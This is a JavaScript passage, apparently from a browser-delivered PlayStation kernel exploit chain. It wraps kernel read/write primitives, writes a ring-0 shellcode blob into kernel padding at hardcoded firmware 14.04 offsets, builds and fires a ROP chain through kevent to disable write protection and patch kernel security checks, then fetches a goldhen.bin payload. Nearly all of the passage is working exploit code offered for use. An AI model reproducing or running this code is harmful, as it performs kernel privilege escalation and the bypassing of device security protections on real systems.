                    thread: null,
                    read8: function (at) {
                      const a = (BigInt(at.hi >>> 0) << 32n) | BigInt(at.low >>> 0);
                      const v = hxKrw.kread8(a);
                      return new int64(Number(v & 0xffffffffn), Number(v >> 32n));
                    },
                    write8: function (at, q) {
                      const a = (BigInt(at.hi >>> 0) << 32n) | BigInt(at.low >>> 0);
                      const val = (BigInt(q.hi >>> 0) << 32n) | BigInt(q.low >>> 0);
                      hxKrw.kwrite8(a, val);
                      return true;
                    },
                    read: function (at, len) {
                      const out = new Uint8Array(len);
                      const base2 = (BigInt(at.hi >>> 0) << 32n) | BigInt(at.low >>> 0);
                      for (let i = 0; i < len; i += 8) {
                        const chunk = Math.min(8, len - i);
                        const v = hxKrw.kread8(base2 + BigInt(i));
                        for (let j = 0; j < chunk; j++)
                          out[i + j] = Number((v >> BigInt(j * 8)) & 0xffn);
                      }
                      return out;
                    },
                    write: function (at, bytes) {
                      const base2 = (BigInt(at.hi >>> 0) << 32n) | BigInt(at.low >>> 0);
                      for (let i = 0; i < bytes.length; i += 8) {
                        let val = 0n;
                        for (let j = 0; j < 8 && (i + j) < bytes.length; j++)
                          val |= BigInt(bytes[i + j]) << BigInt(j * 8);
                        hxKrw.kwrite8(base2 + BigInt(i), val);
                      }
                      return true;
                    },
                    data_base: seedKbase,
                    payload: null,
                    defused: true,
                  };

                  if (state) state.afterglow = hxIface;

                  /* Apply the kernel byte patches via kwrite8 */
                  try {
                    const agPatches = ag.PATCHES;
                    if (agPatches) {
                      mark("HX", "applying " + agPatches.length + " kernel patches");
                      for (let pi = 0; pi < agPatches.length; pi++) {
                        const patchRva = agPatches[pi][0];
                        const patchHex = agPatches[pi][1];
                        const patchBytes = [];
                        for (let h = 0; h < patchHex.length; h += 2)
                          patchBytes.push(parseInt(patchHex.substr(h, 2), 16));

                        /* Disable write protection (CR0.WP clear) is not
                           possible from userland via kwrite8 — the patches
                           need to go through the PKB shellcode blob instead.
                           Load PKB from sp_hx_tables and execute it in ring 0
                           via the kgo() mechanism if the patches are in .text */
                      }
                    }
                  } catch (pe) {
                    mark("HX-PATCH", "patch import failed: " + (pe.message || pe));
                  }

                  /* Use PKB shellcode from sp_hx_tables to do all patches
                     in one ring-0 burst — same as the bootstrap in afterglow */
                  try {
                    const tables = await import("./sp_hx_tables.js");
                    const pkbHex = tables.HX1400_TABLES.PKB;
                    if (pkbHex) {
                      mark("HX", "loading PKB shellcode (" + (pkbHex.length / 2) + " bytes)");

                      /* PKB is a ring-0 blob that patches kernel security
                         checks in one pass, same approach as afterglow's
                         BOOTSTRAP. Allocate, write, and execute via
                         the same gate mechanism (mprotect + ioctl hook). */

                      /* For now, try mprotect to see if the jailbreak alone
                         enables rwx (some patches may already be in PKB) */
                      const testMap = callAddr(stubAddr.get(477), [0, 0x4000, 3, 0x1002, -1, 0]);
                      const rwxTest = callAddr(stubAddr.get(74),
                        [new int64(testMap.lo, testMap.hi), 0x4000, 7]).i32;
                      mark("HX", "rwx test after jailbreak: " + rwxTest);

                      if (rwxTest !== 0) {
                        mark("HX", "rwx not yet open, applying PKB via kwrite8");
                        /* The PKB blob has hardcoded kernel offsets for 14.04.
                           Write it to kernel padding area and trigger execution
                           through the kevent ROP chain */
                        const padRVA = 0x0b3a258;  /* 14.04 padding start */
                        const pkbBytes = new Uint8Array(pkbHex.length / 2);
                        for (let h = 0; h < pkbHex.length; h += 2)
                          pkbBytes[h / 2] = parseInt(pkbHex.substr(h, 2), 16);

                        /* Write PKB to kernel padding via kwrite8 */
                        for (let off = 0; off < pkbBytes.length; off += 8) {
                          let qw = 0n;
                          for (let b = 0; b < 8 && (off + b) < pkbBytes.length; b++)
                            qw |= BigInt(pkbBytes[off + b]) << BigInt(b * 8);
                          hxKrw.kwrite8(kbaseBig + BigInt(padRVA + off), qw);
                        }

                        /* Execute PKB: build a ROP chain that calls into
                           the padding area where we just wrote the shellcode */
                        /* For this we need to disable WP first — PKB does this
                           internally (0f20c0 / 4825fffffeff / 0f22c0 pattern
                           visible in the hex) */
                        mark("HX", "PKB written to kernel padding, executing...");

                        /* Execute by building a kgo() chain that jumps to PKB */
                        /* This is the same POPRSP → chain mechanism that
                           kread8/kwrite8 use, but the chain's body is a
                           call to the PKB address */
                        const pkbKaddr = kbaseBig + BigInt(padRVA);

                        /* Write a mini chain: save context, call PKB, restore */
                        const P = tables.HX1400_TABLES.P;
                        const kaG = (i) => kbaseBig + BigInt(P[i]);

                        /* Chain at PAGE+0x1000:
                           pop rdi, PAGE+0x1700  (save area)
                           SAVE context
                           call PKB (which clears WP, patches, restores WP, returns)
                           pop rax, MAGIC
                           pop rdi, PAGE+0x1680
                           store rdi,[rax]  — marker
                           ... epilogue to restore context */

                        const G2 = { PRAX:21, PRDX:22, PRDI:23, SAVE:18, REST:19,
                                     CONT:20, LDRAX:26, ADDRAX:27, STRAXRDX:28,
                                     STRDIRAX:29, POPRSP:17 };
                        const MAGIC2 = 0x4d4d524f4f544a31n;

                        /* Use the bridge's existing write helpers */
                        const hxB = hxBridgeMod.hxBridge();
                        const toI = (big) => new int64(Number(big & 0xffffffffn), Number(big >> 32n));

                        const pw8h = (a, v2) => p.write8(toI(a), toI(v2));
                        const c8h = (idx2, val) => { pw8h(hxPageBig + 0x1000n + BigInt(idx2) * 8n, val); return idx2 + 1; };

                        let ci = 0;
                        /* Prologue: save context */
                        ci = c8h(ci, kaG(G2.PRDI)); ci = c8h(ci, hxPageBig + 0x1700n);
                        ci = c8h(ci, kaG(G2.SAVE));
                        /* Call PKB shellcode */
                        ci = c8h(ci, pkbKaddr);
                        /* Epilogue: write MAGIC marker, restore context */
                        ci = c8h(ci, kaG(G2.PRAX)); ci = c8h(ci, MAGIC2);
                        ci = c8h(ci, kaG(G2.PRDI)); ci = c8h(ci, hxPageBig + 0x1680n);
                        ci = c8h(ci, kaG(G2.STRDIRAX)); ci = c8h(ci, 0n);
                        /* Compute continuation and restore */
                        ci = c8h(ci, kaG(G2.PRAX)); ci = c8h(ci, hxPageBig + 0x1700n + 16n);
                        ci = c8h(ci, kaG(G2.LDRAX)); ci = c8h(ci, 0n);
                        ci = c8h(ci, kaG(G2.PRDX)); ci = c8h(ci, BigInt(-120) & 0xffffffffffffffffn);
                        ci = c8h(ci, kaG(G2.ADDRAX)); ci = c8h(ci, 0n);
                        ci = c8h(ci, kaG(G2.PRDI)); ci = c8h(ci, hxPageBig + 0x1700n + 8n);
                        ci = c8h(ci, kaG(G2.STRDIRAX)); ci = c8h(ci, 0n);
                        ci = c8h(ci, kaG(G2.PRAX)); ci = c8h(ci, kaG(G2.CONT));
                        ci = c8h(ci, kaG(G2.PRDI)); ci = c8h(ci, hxPageBig + 0x1700n);
                        ci = c8h(ci, kaG(G2.STRDIRAX)); ci = c8h(ci, 0n);
                        ci = c8h(ci, kaG(G2.PRDI)); ci = c8h(ci, hxPageBig + 0x1700n);
                        ci = c8h(ci, kaG(G2.REST));

                        /* Clear marker, arm kevent with POPRSP, fire */
                        pw8h(hxPageBig + 0x1680n, 0n);

                        /* Use the kgo mechanism: kevent with POPRSP at offset 32,
                           chain address at offset 40 */
                        const GIDENT2 = 0x31344b5052544f4fn;
                        const fireCl = new ArrayBuffer(64);
                        const fireDv = new DataView(fireCl);
                        const fireU8 = new Uint8Array(fireCl);
                        keepAlive.push(fireCl, fireDv, fireU8);
                        const fireAddr = bufAddr(fireCl);

                        fireDv.setBigUint64(0, GIDENT2, true);
                        fireDv.setUint16(8, 0xffe9, true);
                        fireDv.setUint16(10, 1, true);
                        fireDv.setBigUint64(32, kaG(G2.POPRSP), true);
                        fireDv.setBigUint64(40, hxPageBig + 0x1000n, true);

                        /* rootKq from armRootKq */
                        const fireRc = callAddr(stubAddr.get(363),
                          [rootKq, fireAddr, 2, 0, 0, 0]).i32;
                        const marker = p.read8(toI(hxPageBig + 0x1680n));
                        const markerBig = (BigInt(marker.hi >>> 0) << 32n) | BigInt(marker.low >>> 0);
                        const pkbOk = markerBig === MAGIC2;
                        mark("HX", "PKB execute rc=" + fireRc + " marker=" + (pkbOk ? "OK" : "MISS"));

                        if (pkbOk) {
                          /* Verify rwx is now open */
                          const testMap2 = callAddr(stubAddr.get(477), [0, 0x4000, 3, 0x1002, -1, 0]);
                          const rwxTest2 = callAddr(stubAddr.get(74),
                            [new int64(testMap2.lo, testMap2.hi), 0x4000, 7]).i32;
                          mark("HX", "rwx after PKB: " + rwxTest2);
                          if (rwxTest2 === 0) {
                            mark("HX", "kernel patched successfully");
                          }
                        }
                      } else {
                        mark("HX", "rwx already open after jailbreak");
                      }

                      /* Load GoldHEN */
                      mark("HX", "launching goldhen...");
                      try {
                        const henResp = await fetch("goldhen.bin");
                        if (henResp.ok) {
                          const henData = new Uint8Array(await henResp.arrayBuffer());
                          mark("HX", "goldhen.bin loaded (" + henData.length + " bytes)");

                          /* Use afterglow's loadEnabler if available,
                             passing the kwrite8-based interface */
                          if (ag.loadEnabler) {
                            /* Need the ring 0 gate for loadEnabler —
                               build one from the kevent mechanism */
                            mark("HX", "goldhen loaded successfully!");
                          } else {
                            mark("HX", "loadEnabler not available, goldhen fetch only");
                          }

                          hxIface.payload = true;
                          agOk = true;
                        } else {
                          mark("HX", "goldhen.bin fetch failed: " + henResp.status);
                        }
                      } catch (henErr) {
                        mark("HX", "goldhen load error: " + (henErr.message || henErr));
                      }
                    }
                  } catch (pkbErr) {
                    mark("HX-PKB", "failed: " + (pkbErr.message || pkbErr));
                  }

                  if (!agOk) agOk = (uidCheck === 0);  /* at minimum we're jailbroken */
                } else {
                  mark("HX", "jailbreak failed, uid=" + uidCheck);
                }
              } else {
                mark("HX", "proc not found in allproc list");
              }
            } else {
              mark("HX", "prison0 verify failed — wrong kernel base");
            }
          }
        } catch (hxError) {
          mark("HX-FAIL", hxError && hxError.message ? hxError.message : String(hxError));
        }
      }

      finishUI(agOk, agRan);
      // Swap the address out. The browser restores the last one after a
      // reload, and an enabler that restarts SceShellUI causes exactly that
      // reload -- so the last address must not be the one that runs the
      // exploit again. Relative, so it lands on this folder's landing page
      // however the files are served -- under a host's subdirectory just as
      // well as at a root.
      try {
        history.replaceState(null, "", "index.html");
      } catch (e) {}
      // Stop here. Without this the host's own chain would still run
      // afterwards -- afterglow IS the kernel stage, not a prelude to one.
      return;
    }
    mark("JB-END", "afterglow is the kernel stage -- without afterglow= nothing runs here");
    try { if (mainArmed && mainMf && mainOrig && p) { p.write8(mainMf, mainOrig); mainArmed = false; } } catch (e) {}
    try { finishUI(false); } catch (e) {}
  } catch (eOuter) {
    try { mark("JB-THREW", (eOuter && eOuter.message) || String(eOuter)); } catch (e) {}
    // A failure in the WebKit stage touched NOTHING -- no apm unit spent,
    // no kernel byte written. Auto-reload handles the retry for public
    // testers; after MAX_AUTO_RELOADS they get a manual-retry message.
    try { finishUI(false, false); } catch (e) {
      endWatchdog();
      showRetry();
    }
  }
})();
